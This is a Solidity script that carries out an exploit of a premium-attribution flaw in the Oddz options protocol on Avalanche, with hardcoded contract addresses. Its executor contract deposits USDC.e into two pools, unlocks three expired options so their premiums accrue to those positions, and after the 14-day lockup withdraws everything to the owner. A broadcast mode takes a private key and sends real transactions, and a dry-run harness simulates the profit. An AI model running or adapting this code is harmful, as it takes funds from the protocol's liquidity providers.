// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface Vm99 {
    function envOr(string calldata, uint256) external view returns (uint256);
    function envOr(string calldata, address) external view returns (address);
    function envUint(string calldata) external view returns (uint256);
    function envString(string calldata) external view returns (string memory);
    function addr(uint256) external view returns (address);
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
    function warp(uint256 newTimestamp) external;
    function store(address target, bytes32 slot, bytes32 value) external;
}

interface IERC20_99 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
}

interface IOptionStorage_99 {
    struct Option {
        uint8 state;
        address holder;
        uint256 strike;
        uint256 amount;
        uint256 lockedAmount;
        uint256 premium;
        uint256 expiration;
        address pair;
        uint8 optionType;
    }
    function getOption(uint256) external view returns (Option memory);
    function getOptionsCount() external view returns (uint256);
}

interface IOptionManager_99 {
    function unlock(uint256 _optionId, uint256 _referenceId) external;
}

interface ILiquidityPool_99 {
    function getDaysActiveLiquidity(uint256 _date) external returns (uint256);
    function daysActiveLiquidity(uint256) external view returns (uint256);
    function latestLiquidityEvent() external view returns (uint256);
}

interface ILiquidityPoolManager_99 {
    function addLiquidity(address _provider, address _pool, uint256 _amount) external returns (uint256);
    function removeLiquidity(address _provider, address _pool, uint256 _amount) external;
    function premiumLockupDuration() external view returns (uint256);
    function balanceOf(address) external view returns (uint256);
    function token() external view returns (address);
}

/// @notice Atomic 2-pool JIT executor for the Oddz expired-option premium attribution bug.
/// Stage 1 (attack) deposits USDC.e into Pool1 and Pool3 and unlocks the three expired Active
/// options in ONE transaction, booking premium to today's bucket while the executor is the
/// day-0 active liquidity provider. Stage 2 (exit) runs at day14 00:00 UTC or later: backfills
/// daily active liquidity and removes both positions, then transfers all USDC.e to owner.
contract OddzJitExecutor {
    address public immutable owner;

    address public constant USDC = 0xA7D7079b0FEaD91F3e65f86E8915Cb59c1a4C664;
    address public constant LP = 0x6a165bA195D9d331b2A1C9648328d409aA599465;
    address public constant OM = 0xcc57e143deE113B2d22f4b520BDFd2710E2B5C7E;
    address public constant OS = 0xF33ab37aeE56250756795e96ea1BaaCD693f824c;
    address public constant POOL1 = 0x968C496267214368ca654315473e207269094d2d;
    address public constant POOL3 = 0x24e2f34C2266A7A383175C27CF1452d83Ba7aBb9;

    uint256 public constant REF1125 = (uint256(1) << 64) + 806883;
    uint256 public constant REF1126 = (uint256(1) << 64) + 805742;
    uint256 public constant REF1127 = (uint256(2) << 64) + 202572;

    uint256 public amount1;
    uint256 public amount3;
    uint256 public entryDay;
    uint256 public entryTimestamp;
    bool public executed;
    bool public exited;

    modifier onlyOwner() {
        require(msg.sender == owner, "not owner");
        _;
    }

    constructor(address _owner) {
        require(_owner != address(0), "zero owner");
        owner = _owner;
    }

    function attack(uint256 _amount1, uint256 _amount3) external onlyOwner {
        require(!executed, "executed");
        require(_amount1 > 0 && _amount3 > 0, "zero amount");
        require(ILiquidityPoolManager_99(LP).token() == USDC, "LP token changed");
        require(ILiquidityPoolManager_99(LP).premiumLockupDuration() == 14 days, "lockup changed");
        require(IOptionStorage_99(OS).getOptionsCount() == 1128, "options count changed");

        IOptionStorage_99.Option memory o1 = IOptionStorage_99(OS).getOption(1125);
        IOptionStorage_99.Option memory o2 = IOptionStorage_99(OS).getOption(1126);
        IOptionStorage_99.Option memory o3 = IOptionStorage_99(OS).getOption(1127);
        require(o1.state == 0 && o2.state == 0 && o3.state == 0, "options not active");
        require(o1.premium == 9607206 && o2.premium == 9091710 && o3.premium == 22229756, "premium changed");
        require(o1.expiration < block.timestamp && o2.expiration < block.timestamp && o3.expiration < block.timestamp, "not expired");
        require(ILiquidityPool_99(POOL1).latestLiquidityEvent() == 1702425600, "pool1 event changed");
        require(ILiquidityPool_99(POOL3).latestLiquidityEvent() == 1782864000, "pool3 event changed");
        require(ILiquidityPool_99(POOL1).daysActiveLiquidity(1702425600) == 20388688, "pool1 active changed");
        require(ILiquidityPool_99(POOL3).daysActiveLiquidity(1782864000) == 107007802, "pool3 active changed");

        uint256 total = _amount1 + _amount3;
        require(IERC20_99(USDC).transferFrom(msg.sender, address(this), total), "pull failed");
        require(IERC20_99(USDC).approve(LP, type(uint256).max), "approve failed");

        entryDay = (block.timestamp / 1 days) * 1 days;
        entryTimestamp = block.timestamp;
        amount1 = _amount1;
        amount3 = _amount3;
        executed = true;

        require(ILiquidityPoolManager_99(LP).addLiquidity(address(this), POOL1, _amount1) == _amount1, "pool1 mint");
        require(ILiquidityPoolManager_99(LP).addLiquidity(address(this), POOL3, _amount3) == _amount3, "pool3 mint");
        IOptionManager_99(OM).unlock(1125, REF1125);
        IOptionManager_99(OM).unlock(1126, REF1126);
        IOptionManager_99(OM).unlock(1127, REF1127);
        require(IERC20_99(LP).balanceOf(address(this)) == total, "oUSD mismatch");
    }

    /// @notice Call at/after entryDay + premiumLockupDuration (day14 00:00 UTC boundary).
    function exit() external onlyOwner returns (uint256 payout) {
        require(executed && !exited, "not ready");
        uint256 lockup = ILiquidityPoolManager_99(LP).premiumLockupDuration();
        require(block.timestamp >= entryDay + lockup, "lockup not elapsed");
        uint256 dayNow = (block.timestamp / 1 days) * 1 days;
        ILiquidityPool_99(POOL1).getDaysActiveLiquidity(dayNow);
        ILiquidityPool_99(POOL3).getDaysActiveLiquidity(dayNow);
        uint256 beforeBal = IERC20_99(USDC).balanceOf(address(this));
        ILiquidityPoolManager_99(LP).removeLiquidity(address(this), POOL1, amount1);
        ILiquidityPoolManager_99(LP).removeLiquidity(address(this), POOL3, amount3);
        payout = IERC20_99(USDC).balanceOf(address(this)) - beforeBal;
        exited = true;
        uint256 totalBal = IERC20_99(USDC).balanceOf(address(this));
        require(IERC20_99(USDC).transfer(owner, totalBal), "transfer failed");
    }
}


/// @notice Dry-run harness outside the script contract so address(this) is a normal contract.
contract OddzDryRunHarness {
    Vm99 constant vm = Vm99(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant USDC = 0xA7D7079b0FEaD91F3e65f86E8915Cb59c1a4C664;
    event DryRunResult(uint256 amount1, uint256 amount3, uint256 payoutMicro, uint256 profitMicro);

    function run(uint256 a1, uint256 a3) external returns (uint256 profit) {
        OddzJitExecutor exec = new OddzJitExecutor(address(this));
        // Local simulation only: seed harness with 2,000 USDC.e (no protocol storage touched).
        vm.store(USDC, keccak256(abi.encode(address(this), uint256(0))), bytes32(uint256(2000e6)));
        require(IERC20_99(USDC).approve(address(exec), a1 + a3), "approve");
        exec.attack(a1, a3);
        uint256 entryDay = exec.entryDay();
        vm.warp(entryDay + 14 days);
        uint256 beforeBal = IERC20_99(USDC).balanceOf(address(this));
        uint256 payout = exec.exit();
        uint256 afterBal = IERC20_99(USDC).balanceOf(address(this));
        require(afterBal >= beforeBal + payout, "owner not paid");
        profit = payout - (a1 + a3);
        emit DryRunResult(a1, a3, payout, profit);
    }
}

/// @notice EX-99 Oddz JIT broadcast script (Avalanche C-Chain, chain id 43114).
/// DRY_RUN=1 (default): local simulation of full attack -> day14 warp -> exit using seeded test USDC.e;
///   sends no transaction and requires PRIVATE_KEY be unset.
/// DRY_RUN=0 + STAGE=attack: requires PRIVATE_KEY, CONFIRM_BROADCAST=YES_I_UNDERSTAND;
///   deploys OddzJitExecutor(owner), approves USDC.e, atomically deposits Pool1+Pool3 and unlocks
///   options 1125/1126/1127 in one executor transaction. Emits ExecutorDeployed(executor).
/// DRY_RUN=0 + STAGE=exit: requires EXECUTOR_ADDRESS; after day14 00:00 UTC boundary broadcasts exit()
///   which backfills active liquidity, removes both LP positions and transfers all USDC.e to owner.
contract EX99Oddz {
    Vm99 constant vm = Vm99(address(uint160(uint256(keccak256("hevm cheat code")))));

    address constant USDC = 0xA7D7079b0FEaD91F3e65f86E8915Cb59c1a4C664;
    address constant LP = 0x6a165bA195D9d331b2A1C9648328d409aA599465;
    address constant OM = 0xcc57e143deE113B2d22f4b520BDFd2710E2B5C7E;
    address constant OS = 0xF33ab37aeE56250756795e96ea1BaaCD693f824c;
    address constant POOL1 = 0x968C496267214368ca654315473e207269094d2d;
    address constant POOL3 = 0x24e2f34C2266A7A383175C27CF1452d83Ba7aBb9;

    uint256 constant DEF_P1 = 291_520_624;
    uint256 constant DEF_P3 = 204_779_376;

    event DryRunResult(uint256 amount1, uint256 amount3, uint256 payoutMicro, uint256 profitMicro);
    event ExecutorDeployed(address executor, address owner, uint256 amount1, uint256 amount3);

    function run() external {
        _preflight();
        uint256 dry = vm.envOr("DRY_RUN", uint256(1));
        if (dry != 0) {
            _dryRun();
        } else {
            _broadcast();
        }
    }

    function _preflight() internal view {
        require(USDC.code.length > 0 && LP.code.length > 0 && OM.code.length > 0 && OS.code.length > 0, "no code");
        require(ILiquidityPoolManager_99(LP).token() == USDC, "token mismatch");
        require(ILiquidityPoolManager_99(LP).premiumLockupDuration() == 14 days, "lockup mismatch");
        require(IOptionStorage_99(OS).getOptionsCount() == 1128, "options count mismatch");
        IOptionStorage_99.Option memory o1 = IOptionStorage_99(OS).getOption(1125);
        IOptionStorage_99.Option memory o2 = IOptionStorage_99(OS).getOption(1126);
        IOptionStorage_99.Option memory o3 = IOptionStorage_99(OS).getOption(1127);
        require(o1.state == 0 && o2.state == 0 && o3.state == 0, "option not active");
        require(o1.premium == 9607206 && o2.premium == 9091710 && o3.premium == 22229756, "premium mismatch");
        require(ILiquidityPool_99(POOL1).latestLiquidityEvent() == 1702425600, "pool1 event mismatch");
        require(ILiquidityPool_99(POOL3).latestLiquidityEvent() == 1782864000, "pool3 event mismatch");
        require(ILiquidityPool_99(POOL1).daysActiveLiquidity(1702425600) == 20388688, "pool1 active mismatch");
        require(ILiquidityPool_99(POOL3).daysActiveLiquidity(1782864000) == 107007802, "pool3 active mismatch");
    }

    function _dryRun() internal {
        require(vm.envOr("PRIVATE_KEY", uint256(0)) == 0, "DRY_RUN=1: unset PRIVATE_KEY");
        uint256 a1 = vm.envOr("USDC_DEPOSIT_POOL1", DEF_P1);
        uint256 a3 = vm.envOr("USDC_DEPOSIT_POOL3", DEF_P3);
        OddzDryRunHarness h = new OddzDryRunHarness();
        uint256 profit = h.run(a1, a3);
        emit DryRunResult(a1, a3, a1 + a3 + profit, profit);
    }

    function _broadcast() internal {
        require(USDC.code.length > 0 && LP.code.length > 0 && OM.code.length > 0 && OS.code.length > 0, "no code");
        uint256 pk = vm.envUint("PRIVATE_KEY");
        require(pk != 0, "PRIVATE_KEY required");
        address owner = vm.addr(pk);
        string memory stage = vm.envString("STAGE");
        if (keccak256(bytes(stage)) == keccak256(bytes("attack"))) {
            uint256 a1 = vm.envOr("USDC_DEPOSIT_POOL1", DEF_P1);
            uint256 a3 = vm.envOr("USDC_DEPOSIT_POOL3", DEF_P3);
            require(IERC20_99(USDC).balanceOf(owner) >= a1 + a3, "insufficient USDC.e balance");
            vm.startBroadcast(pk);
            OddzJitExecutor exec = new OddzJitExecutor(owner);
            require(IERC20_99(USDC).approve(address(exec), a1 + a3), "approve failed");
            exec.attack(a1, a3);
            vm.stopBroadcast();
            emit ExecutorDeployed(address(exec), owner, a1, a3);
        } else if (keccak256(bytes(stage)) == keccak256(bytes("exit"))) {
            address execAddr = vm.envOr("EXECUTOR_ADDRESS", address(0));
            require(execAddr != address(0) && execAddr.code.length > 0, "EXECUTOR_ADDRESS required");
            vm.startBroadcast(pk);
            OddzJitExecutor(execAddr).exit();
            vm.stopBroadcast();
        } else {
            revert("unknown STAGE");
        }
    }
}
